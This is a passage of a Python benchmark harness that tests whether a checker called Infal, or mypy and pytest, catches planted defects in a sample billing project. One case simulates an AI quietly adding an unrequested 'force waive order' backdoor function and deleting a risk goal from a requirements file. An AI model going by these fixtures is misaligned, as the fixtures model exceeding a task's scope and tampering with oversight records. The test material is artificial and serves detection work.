            "from shared.money import calc_express_shipping\n\n"
            "def test_express_weak() -> None:\n"
            "    assert calc_express_shipping(0) == 0\n"
            "    assert calc_express_shipping(1) == 800\n",
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(py_dir, ["shared", "mobile", "services"], ["."])
        return {
            "id": "H2-03_WEAK_NEW_FEATURE_TEST",
            "group": "H2_BROWNFIELD_EVOLUTION",
            "kind": "defect_guard",
            "title": "New Feature Evolution With Buggy Multiplier + Weak Unit Tests (Only qty=0,1)",
            "infal": {
                "caught": inf_caught,
                "detail": f"progress blocked (verdict={pj.get('verdict')}, adequacy={ta.get('verdict')}, survived={ta.get('survived')}, {dt_i:.0f}ms)",
            },
            "python": {"caught": py_caught, "detail": f"full-repo {py_det}"},
        }


def h2_04_goal_drift_scope_creep(infal_exe: Path) -> dict:
    """Round 3 evolution quietly injects unrequested exported backdoor `强制免单` into 4-level checkout."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h2_brownfield_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h2_brownfield_5mod" / "python", py_dir)

        api_dir = inf_dir / "services" / "billing" / "src" / "api"
        rc_lk, _, err_lk, _ = run_cmd(
            [str(infal_exe), "goal", "lock", "checkout.infal", "--goals", "infal.goals.json", "-o", "infal.goals.lock.json", "--json"],
            api_dir,
        )
        assert rc_lk == 0, err_lk

        # AI adds unrequested public export + tampers with goals file
        ck_inf = api_dir / "checkout.infal"
        ck_inf.write_text(
            ck_inf.read_text(encoding="utf-8")
            + "\n#方法 强制免单，公开，纯函数，参数（小计分: 整数），返回 整数\n  #返回 0\n",
            encoding="utf-8",
        )
        g_data = json.loads((api_dir / "infal.goals.json").read_text(encoding="utf-8"))
        g_data["goals"] = g_data["goals"][:2]  # silently dropped G-03 risk goal
        (api_dir / "infal.goals.drifted.json").write_text(json.dumps(g_data, ensure_ascii=False, indent=2), encoding="utf-8")

        rc_dr, out_dr, _, dt_i = run_cmd(
            [str(infal_exe), "goal", "drift", "checkout.infal", "--goals", "infal.goals.drifted.json", "--lock", "infal.goals.lock.json", "--json"],
            api_dir,
        )
        drj = parse_last_json(out_dr) or {}
        codes = sorted({f.get("code") for f in drj.get("findings", [])})
        inf_caught = (
            rc_dr != 0
            and drj.get("driftDetected") is True
            and "UNBOUND_SCOPE_CREEP_EXPORT" in codes
            and "GOAL_DELETED_OR_TAMPERED" in codes
        )

        # Python: adding an unrequested public backdoor function passes full-repo mypy --strict + pytest!
        ck_py = py_dir / "services" / "billing" / "src" / "api" / "checkout.py"
        ck_py.write_text(
            ck_py.read_text(encoding="utf-8") + "\n\ndef force_waive_order(subtotal_cents: int) -> int:\n    return 0\n",
            encoding="utf-8",
        )
        py_caught, py_det, _ = check_python_project(py_dir, ["shared", "mobile", "services"], ["."])
        return {
            "id": "H2-04_GOAL_DRIFT_AND_SCOPE_CREEP",
            "group": "H2_BROWNFIELD_EVOLUTION",
            "kind": "defect_guard",
            "title": "Requirement Drift + Unrequested Public Backdoor Export in 4-Level Checkout",
            "infal": {
                "caught": inf_caught,
                "detail": f"goal drift BLOCKED ({', '.join(codes)}, {dt_i:.0f}ms)",
            },
            "python": {"caught": py_caught, "detail": f"full-repo {py_det}"},
        }


def h2_05_legitimate_evolution_pass(infal_exe: Path) -> dict:
    """Anti-false-positive check: a genuinely clean refactor + full boundary tests + locked goals passes 100%."""
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        inf_dir = root / "infal"
        py_dir = root / "py"
        shutil.copytree(HERE / "h2_brownfield_5mod" / "infal", inf_dir)
        shutil.copytree(HERE / "h2_brownfield_5mod" / "python", py_dir)

        api_dir = inf_dir / "services" / "billing" / "src" / "api"
        t0 = time.perf_counter()
        rc_lk, _, err_lk, _ = run_cmd(
            [str(infal_exe), "goal", "lock", "checkout.infal", "--goals", "infal.goals.json", "-o", "infal.goals.lock.json", "--json"],
            api_dir,
        )
        assert rc_lk == 0, err_lk
        # Clean refactor inside shared/money preserving exact behavior via verify-patch --apply
        good_patch = [
            {
                "op": "replace_fn",
                "name": "核算满减金额",
                "code": "#方法 核算满减金额，公开，纯函数，关键规则，参数（小计分: 整数），返回 整数\n"
                "  #令 门槛: 整数 = 10000\n"
                "  #如果 小计分 小于 门槛\n"
                "    #返回 0\n"
                "  #返回 1000",
            }
        ]
        (inf_dir / "good_patch.json").write_text(json.dumps(good_patch, ensure_ascii=False), encoding="utf-8")
        rc_vp, out_vp, _, _ = run_cmd(
            [str(infal_exe), "verify-patch", "shared/money.infal", "--patch", "good_patch.json", "--apply", "--no-ai", "--json"],
            inf_dir,
        )
        vpj = parse_last_json(out_vp) or {}
        rc_m, out_m, _, _ = run_cmd([str(infal_exe), "mutate", "checkout.infal", "--max-mutants", "96", "--json"], api_dir)
        mj = parse_last_json(out_m) or {}
        rc_gs, out_gs, _, _ = run_cmd(
            [str(infal_exe), "goal", "status", "checkout.infal", "--goals", "infal.goals.json", "--lock", "infal.goals.lock.json", "--json"],
            api_dir,
        )
        gsj = parse_last_json(out_gs) or {}
        rc_sc, out_sc, _, _ = run_cmd(
            [str(infal_exe), "goal", "showcase", "checkout.infal", "--goals", "infal.goals.json", "--lock", "infal.goals.lock.json", "--json"],
            api_dir,
        )
        scj = parse_last_json(out_sc) or {}
        dt_i = (time.perf_counter() - t0) * 1000.0
        inf_ok = (
            rc_vp == 0
            and vpj.get("applied") is True
            and rc_m == 0
            and mj.get("verdict") == "STRONG"
            and rc_gs == 0
            and gsj.get("deliveryGate") == "COMPLETE_READY_TO_STOP"
            and gsj.get("verifiedRequiredGoals") == 3
            and rc_sc == 0
            and scj.get("deliveryGate") == "COMPLETE_READY_TO_STOP"
            and scj.get("drift", {}).get("blockingCount") == 0
        )

        # Same clean refactor in Python
        m_py = py_dir / "shared" / "money.py"
        m_py.write_text(
            m_py.read_text(encoding="utf-8").replace(
                "return 1000 if subtotal_cents >= 10000 else 0",
                "threshold = 10000\n    return 1000 if subtotal_cents >= threshold else 0",
            ),
            encoding="utf-8",
        )
        py_err, py_det, _ = check_python_project(py_dir, ["shared", "mobile", "services"], ["."])
        return {
            "id": "H2-05_LEGITIMATE_EVOLUTION_PASS",
            "group": "H2_BROWNFIELD_EVOLUTION",
            "kind": "anti_false_positive_baseline",
            "title": "Legitimate Cross-Module Refactor Passes All Gates + Live Human Showcase (Anti-False-Positive)",
            "infal": {
                "passed": inf_ok,
                "detail": (
                    f"verify-patch applied={vpj.get('applied')}, mutate={mj.get('verdict')} "
                    f"({mj.get('killedByTests')}/{mj.get('effectiveMutants')}), "
                    f"goal={gsj.get('deliveryGate')} ({gsj.get('verifiedRequiredGoals')}/{gsj.get('totalRequiredGoals')}), "
                    f"showcase={scj.get('deliveryGate')} (drift={scj.get('drift', {}).get('blockingCount')}, {dt_i:.0f}ms)"
                ),
            },
            "python": {"passed": not py_err, "detail": py_det},
        }


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--infal", required=True)
    ap.add_argument("--out", required=True)
    args = ap.parse_args()
    infal_exe = Path(args.infal).resolve()

    cases = [
        h1_00_clean_baseline,
        h1_01_cross_module_edge_bug,
        h1_02_cross_module_effect_creep,
        h1_03_cross_module_3hop_sql_taint,
        h1_04_cross_module_pii_exfil,
        h1_05_cross_module_duplicate_side_effect,
        h1_06_cross_module_v21_risk_floor,
        h2_01_deep_4level_regression_patch,
        h2_02_code_and_test_tampering_frozen_lock,
        h2_03_weak_new_feature_test,
        h2_04_goal_drift_scope_creep,
        h2_05_legitimate_evolution_pass,
    ]

    records = []
    inf_caught_total, py_caught_total, defect_total = 0, 0, 0
    inf_base_pass, py_base_pass, base_total = 0, 0, 0

    for fn in cases:
        r = fn(infal_exe)
        records.append(r)
        if r["kind"] == "defect_guard":
            defect_total += 1
            ic = bool(r["infal"]["caught"])
            pc = bool(r["python"]["caught"])
            if ic:
                inf_caught_total += 1
            if pc:
                py_caught_total += 1
            print(
                f"[{r['id']}] Infal:{'CAUGHT' if ic else 'MISSED'} | Python:{'CAUGHT' if pc else 'MISSED'}",
                flush=True,
            )
        else:
            base_total += 1
            ip = bool(r["infal"]["passed"])
            pp = bool(r["python"]["passed"])
            if ip:
                inf_base_pass += 1
            if pp:
                py_base_pass += 1
            print(
                f"[{r['id']}] (Baseline) Infal:{'PASS' if ip else 'FAIL'} | Python:{'PASS' if pp else 'FAIL'}",
                flush=True,
            )

    summary = {
        "defectGuardsTotal": defect_total,
        "infalDefectGuardsCaught": inf_caught_total,
        "pythonDefectGuardsCaught": py_caught_total,
        "antiFalsePositiveTotal": base_total,
        "infalBaselinesPassed": inf_base_pass,
        "pythonBaselinesPassed": py_base_pass,
    }
    print("\nSUMMARY:")
    print(f"  Defect Guards Caught : Infal {inf_caught_total}/{defect_total} | Python {py_caught_total}/{defect_total}")
    print(f"  Clean Baselines Pass : Infal {inf_base_pass}/{base_total} | Python {py_base_pass}/{base_total}")

    out_p = Path(args.out)
    out_p.parent.mkdir(parents=True, exist_ok=True)
    payload = {
        "pillar": "Pillar 4: Hardcore 5-Module Architecture & 4-Level-Deep Brownfield Evolution Benchmark",
        "os": platform.platform(),
        "cpu": platform.processor(),
        "cores": os.cpu_count(),
        "summary": summary,
        "cases": records,
    }
    out_p.write_text(json.dumps(payload, ensure_ascii=False, indent=2), encoding="utf-8")
    return 0


if __name__ == "__main__":
    sys.exit(main())
